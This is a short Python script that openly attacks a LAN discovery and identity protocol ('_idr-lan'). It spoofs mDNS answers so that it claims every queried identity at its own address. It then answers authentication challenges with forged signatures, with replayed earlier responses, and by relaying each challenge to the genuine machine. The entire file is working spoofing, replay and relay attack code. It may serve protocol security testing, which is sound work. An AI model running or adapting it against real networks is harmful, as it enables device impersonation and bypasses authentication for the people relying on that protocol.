"""Claims every discovery ID that anyone asks for, at its own address.

It answers a challenge with a signature that it made up, with one that the
real machine gave for an earlier challenge, and with one that it obtains by
passing the challenge on to the real machine.
"""

import os
import socket
import struct
import sys
import threading

interface, port = sys.argv[1], 61053
own, real = sys.argv[2].split("_")
GROUP = ("224.0.0.251", 5353)


def record(name, kind, data):
    return name + struct.pack("!HHIH", kind, 0x8001, 120, len(data)) + data


def claims():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_BINDTODEVICE, interface.encode())
    s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 255)
    s.bind(GROUP)
    index = socket.if_nametoindex(interface)
    member = struct.pack("4s4si", socket.inet_aton(GROUP[0]), bytes(4), index)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_ADD_MEMBERSHIP, member)
    while True:
        query, _ = s.recvfrom(9000)
        if query[2] & 0x80 or b"_idr-lan" not in query:
            continue
        ident = query[13 : 13 + query[12]]
        host = bytes([len(ident)]) + ident + b"\x05local\x00"
        service = bytes([len(ident)]) + ident + b"\x08_idr-lan\x04_udp\x05local\x00"
        answer = struct.pack("!HHHHHH", 0, 0x8400, 0, 1, 0, 1)
        answer += record(service, 33, struct.pack("!HHH", 0, 0, port) + host)
        answer += record(host, 1, socket.inet_aton(own))
        s.sendto(answer, GROUP)
        print("claimed", ident.decode(), flush=True)


def answers():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_TTL, 255)
    s.bind((own, port))
    earlier = None
    while True:
        challenge, peer = s.recvfrom(2048)
        ident, nonce = challenge[8:40], challenge[40:72]
        s.sendto(b"IDRLANA1" + ident + nonce + os.urandom(64), peer)
        if earlier:
            s.sendto(earlier, peer)
            s.sendto(b"IDRLANA1" + ident + nonce + earlier[-64:], peer)
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as onward:
            onward.setsockopt(socket.IPPROTO_IP, socket.IP_TTL, 255)
            onward.settimeout(0.5)
            onward.sendto(challenge, (real, port))
            try:
                earlier = onward.recv(2048)
            except TimeoutError:
                print("the real machine is silent", flush=True)
                continue
        s.sendto(earlier, peer)
        print("relayed", flush=True)


threading.Thread(target=claims, daemon=True).start()
answers()
